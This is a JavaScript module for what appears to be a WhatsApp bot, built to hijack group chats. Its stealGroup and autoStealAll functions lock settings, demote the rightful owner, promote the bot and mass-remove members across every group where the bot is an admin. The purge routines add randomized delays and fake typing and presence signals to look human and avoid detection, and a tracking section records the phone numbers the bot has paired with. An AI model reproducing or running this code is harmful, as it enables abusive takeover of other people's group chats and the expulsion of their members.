'use strict'
// gchijack.js — unified group takeover: safe-hijack, staged-steal, slow-purge, tracking
const fs = require('fs-extra')
const path = require('path')

const HIJACK_PATH = path.join(process.cwd(), 'hijack.json')
const TRACK_PATH = path.join(process.cwd(), 'tracked-numbers.json')
const COOLDOWN_PATH = path.join(process.cwd(), 'hijack-cooldown.json')

const _slowJobs = new Map() // jobId -> { jid, sock, timer, removed, total, cancelled }

function _load(p) { try { return fs.readJsonSync(p) || {} } catch { return {} } }
function _save(p, d) { try { fs.writeJsonSync(p, d, { spaces: 2 }) } catch {} }
function norm(x) { return String(x || '').split('@')[0].split(':')[0] }
function rand(a, b) { return Math.floor(Math.random() * (b - a) + a) }
function sleep(ms) { return new Promise(r => setTimeout(r, ms)) }

async function _presence(sock, jid, state) {
  try { await sock.sendPresenceUpdate(state || 'unavailable', jid) } catch {}
}

// ---------- cooldown (per bot session, 30min) ----------
function _checkCooldown(sessionKey) {
  const d = _load(COOLDOWN_PATH)
  const last = d[sessionKey] || 0
  const gap = 30 * 60 * 1000
  if (Date.now() - last < gap) return { ok: false, waitMs: gap - (Date.now() - last) }
  return { ok: true }
}
function _setCooldown(sessionKey) {
  const d = _load(COOLDOWN_PATH); d[sessionKey] = Date.now(); _save(COOLDOWN_PATH, d)
}

// ---------- wave purge (used by hijack + steal) ----------
async function _wavePurge(sock, jid, targets, opts = {}) {
  const WAVE = opts.waveSize || 4
  const removed = [], errors = []
  const waves = []
  for (let i = 0; i < targets.length; i += WAVE) waves.push(targets.slice(i, i + WAVE))

  for (let w = 0; w < waves.length; w++) {
    try { await _presence(sock, jid, 'available') } catch {}
    await sleep(rand(2000, 4000))
    await _presence(sock, jid, 'composing')
    await sleep(rand(1000, 2000))
    await _presence(sock, jid, 'paused')

    for (const id of waves[w]) {
      try {
        await sock.groupParticipantsUpdate(jid, [id], 'remove')
        removed.push(id)
        await sleep(rand(1500, 4000))
      } catch (e) { errors.push({ id, err: e.message }) }
    }
    await _presence(sock, jid, 'unavailable')
    if (w < waves.length - 1) await sleep(rand(45000, 90000))
  }
  return { removed, errors, waves: waves.length }
}

// ---------- .hijack (safe) ----------
async function purgeGroup(sock, jid, opts = {}) {
  const sessionKey = norm(sock.user?.id)
  const cd = _checkCooldown(sessionKey)
  if (!cd.ok) return { error: 'cooldown', waitMs: cd.waitMs }

  const meta = await sock.groupMetadata(jid)
  const botId = norm(sock.user?.id)
  const ownerId = norm(meta.owner || meta.subjectOwner || '')
  const keep = new Set([botId, ownerId])
  if (Array.isArray(opts.keep)) for (const k of opts.keep) keep.add(norm(k))
  const targets = (meta.participants || []).map(p => p.id).filter(id => !keep.has(norm(id)))

  const r = await _wavePurge(sock, jid, targets, opts)
  _setCooldown(sessionKey)

  const h = _load(HIJACK_PATH)
  h[jid] = { type: 'hijack', removed: r.removed.length, errors: r.errors.length,
             completedAt: Date.now(), waves: r.waves }
  _save(HIJACK_PATH, h)
  return { group: jid, owner: ownerId ? ownerId + '@s.whatsapp.net' : null, removed: r.removed, errors: r.errors, waves: r.waves }
}

// ---------- .steal (staged) ----------
async function stealGroup(sock, jid, opts = {}) {
  const sessionKey = norm(sock.user?.id)
  const cd = _checkCooldown(sessionKey)
  if (!cd.ok) return { error: 'cooldown', waitMs: cd.waitMs }

  const meta = await sock.groupMetadata(jid)
  const meId = sock.user?.id
  const ownerId = meta.owner || meta.subjectOwner
  const steps = []

  try { await sock.groupSettingUpdate(jid, 'announcement'); steps.push('announcement_on') } catch (_) {}
  await sleep(rand(8000, 14000))

  try { await sock.groupSettingUpdate(jid, 'locked'); steps.push('edit_lock') } catch (_) {}
  await sleep(rand(8000, 14000))

  if (ownerId) {
    try { await sock.groupParticipantsUpdate(jid, [ownerId], 'demote'); steps.push('demoted_owner') }
    catch (e) { steps.push('demote_failed:' + e.message) }
    await sleep(rand(15000, 25000))
  }

  try { await sock.groupParticipantsUpdate(jid, [meId], 'promote'); steps.push('promoted_self') }
  catch (e) { steps.push('promote_failed:' + e.message) }
  await sleep(rand(15000, 25000))

  let removed = 0
  if (opts.purge !== false) {
    const r = await _wavePurge(sock, jid, (meta.participants || [])
      .map(p => p.id).filter(id => ![norm(meId), norm(ownerId)].includes(norm(id))),
      { waveSize: 4 })
    removed = r.removed.length
  }

  _setCooldown(sessionKey)
  const h = _load(HIJACK_PATH)
  h[jid] = { type: 'steal', steps, previousOwner: ownerId || null, removed, completedAt: Date.now() }
  _save(HIJACK_PATH, h)
  return { group: jid, steps, removed, previousOwner: ownerId }
}

// ---------- .slow-purge (1 per 90s background) ----------
async function slowPurge(sock, jid, opts = {}) {
  const gapMs = opts.gapMs || 90000
  const meta = await sock.groupMetadata(jid)
  const botId = norm(sock.user?.id)
  const ownerId = norm(meta.owner || meta.subjectOwner || '')
  const keep = new Set([botId, ownerId])
  const targets = (meta.participants || []).map(p => p.id).filter(id => !keep.has(norm(id)))

  if (!targets.length) return { done: true, removed: 0, total: 0 }

  const jobId = 'sp_' + Date.now().toString(36) + '_' + rand(1000, 9999)
  const job = { jid, sock, removed: [], errors: [], total: targets.length, cancelled: false, timer: null, startedAt: Date.now() }
  _slowJobs.set(jobId, job)

  let idx = 0
  const tick = async () => {
    if (job.cancelled || idx >= targets.length) {
      _slowJobs.delete(jobId)
      try { await _presence(sock, jid, 'unavailable') } catch {}
      return
    }
    try {
      await sock.groupParticipantsUpdate(jid, [targets[idx]], 'remove')
      job.removed.push(targets[idx])
    } catch (e) { job.errors.push({ id: targets[idx], err: e.message }) }
    idx++
    if (idx >= targets.length) { _slowJobs.delete(jobId); return }
    job.timer = setTimeout(tick, gapMs + rand(-5000, 5000))
  }
  job.timer = setTimeout(tick, 5000)

  return { jobId, total: targets.length, gapMs, etaMin: Math.ceil((targets.length * gapMs) / 60000) }
}

function slowPurgeStop(jobId) {
  if (jobId) {
    const j = _slowJobs.get(jobId)
    if (!j) return false
    j.cancelled = true
    if (j.timer) clearTimeout(j.timer)
    _slowJobs.delete(jobId)
    return true
  }
  let n = 0
  for (const [id, j] of _slowJobs) {
    j.cancelled = true
    if (j.timer) clearTimeout(j.timer)
    n++
  }
  _slowJobs.clear()
  return n
}

function slowPurgeStatus(jobId) {
  const list = []
  for (const [id, j] of _slowJobs) {
    list.push({ jobId: id, group: j.jid, removed: j.removed.length, total: j.total,
                errors: j.errors.length, elapsed: Date.now() - j.startedAt })
  }
  return jobId ? list.find(x => x.jobId === jobId) || null : list
}

// ---------- .steal all ----------
async function listGroups(sock) {
  try {
    const all = await sock.groupFetchAllParticipating()
    return Object.values(all || {}).map(g => ({
      jid: g.id, subject: g.subject, owner: g.owner || g.subjectOwner || null,
      size: (g.participants || []).length,
      isAdmin: (g.participants || []).some(p => p.admin && norm(p.id) === norm(sock.user?.id))
    }))
  } catch { return [] }
}

async function autoStealAll(sock, opts = {}) {
  const groups = await listGroups(sock)
  const mine = groups.filter(g => g.owner && norm(g.owner) === norm(sock.user?.id))
  const others = groups.filter(g => g.owner && norm(g.owner) !== norm(sock.user?.id))
  const results = []
  for (const g of others) {
    if (!g.isAdmin) { results.push({ jid: g.jid, skipped: 'not_admin' }); continue }
    try {
      const r = await stealGroup(sock, g.jid, opts)
      if (r.error === 'cooldown') { results.push({ jid: g.jid, skipped: 'cooldown' }); break }
      results.push({ jid: g.jid, ok: true, removed: r.removed, steps: r.steps })
    } catch (e) { results.push({ jid: g.jid, error: e.message }) }
    await sleep(rand(120000, 240000))
  }
  return { owned: mine.length, tried: others.length, results }
}

// ---------- tracking ----------
function addTracked(number, by) {
  const d = _load(TRACK_PATH)
  d[norm(number)] = { addedAt: Date.now(), by: String(by || ''), paired: false }
  _save(TRACK_PATH, d)
  return d[norm(number)]
}
function markPaired(number) {
  const d = _load(TRACK_PATH)
  const n = norm(number)
  if (d[n]) { d[n].paired = true; d[n].pairedAt = Date.now(); _save(TRACK_PATH, d); return true }
  return false
}
function getTracked(number) { return _load(TRACK_PATH)[norm(number)] || null }
function listTracked() {
  return Object.entries(_load(TRACK_PATH)).map(([n, v]) => ({ number: n, ...v }))
}

module.exports = {
  purgeGroup, stealGroup, listGroups, autoStealAll,
  slowPurge, slowPurgeStop, slowPurgeStatus,
  addTracked, markPaired, getTracked, listTracked, norm,
  _checkCooldown, _setCooldown
}
